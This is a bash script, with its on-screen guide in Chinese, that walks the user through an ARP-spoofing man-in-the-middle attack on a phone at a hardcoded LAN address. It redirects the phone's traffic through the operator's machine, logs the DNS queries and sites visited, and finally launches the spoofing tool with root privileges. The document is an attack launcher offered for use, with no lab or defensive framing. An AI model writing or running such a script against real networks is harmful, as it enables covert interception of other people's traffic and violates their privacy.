#!/bin/bash

echo "╔════════════════════════════════════════════════════════════╗"
echo "║     網路流量監聽 - 完整使用指南                            ║"
echo "╚════════════════════════════════════════════════════════════╝"
echo ""

# 設定變數
INTERFACE="enp0s3"
GATEWAY="192.168.0.1"
TARGET="192.168.0.156"

echo "📋 目標資訊:"
echo "   網路介面: $INTERFACE"
echo "   閘道 IP: $GATEWAY"
echo "   目標 IP: $TARGET (手機)"
echo ""

echo "🎯 使用步驟:"
echo ""
echo "步驟 1: 在 終端 1 執行 ARP 欺騙 (選擇監聽模式)"
echo "----------------------------------------"
echo "sudo ./nidman $INTERFACE $GATEWAY $TARGET"
echo ""
echo "   → 程式會詢問模式,請選擇: 2 (監聽模式)"
echo "   → 這會讓所有流量經過你的電腦"
echo ""

echo "步驟 2: 在 終端 2 執行流量監聽"
echo "----------------------------------------"
echo "sudo ./traffic_monitor $INTERFACE $TARGET"
echo ""
echo "   → 這會開始監聽並顯示手機訪問的網站"
echo "   → 所有記錄會儲存到日誌檔案"
echo ""

echo "📱 測試:"
echo "   1. 在手機上打開 YouTube"
echo "   2. 觀察終端 2 會顯示 DNS 查詢和連線資訊"
echo "   3. 你會看到類似:"
echo "      - DNS 查詢: www.youtube.com"
echo "      - DNS 查詢: googlevideo.com"
echo "      - HTTPS 連線到 YouTube 伺服器"
echo ""

echo "⚠️  注意事項:"
echo "   • 需要兩個終端視窗"
echo "   • 都需要 root 權限 (使用 sudo)"
echo "   • HTTPS 流量已加密,只能看到 IP,看不到內容"
echo "   • DNS 查詢可以看到完整網域名稱"
echo "   • HTTP 流量可以看到完整 URL (但現在很少用 HTTP)"
echo ""

echo "🛑 停止監聽:"
echo "   在兩個終端都按 Ctrl+C"
echo "   程式會自動恢復網路設定"
echo ""

echo "📊 查看日誌:"
echo "   日誌檔案: traffic_YYYYMMDD_HHMMSS.log"
echo "   使用: cat traffic_*.log | grep -i youtube"
echo ""

echo "════════════════════════════════════════════════════════════"
echo ""
read -p "按 Enter 開始執行步驟 1 (ARP 欺騙)..."

sudo ./nidman $INTERFACE $GATEWAY $TARGET
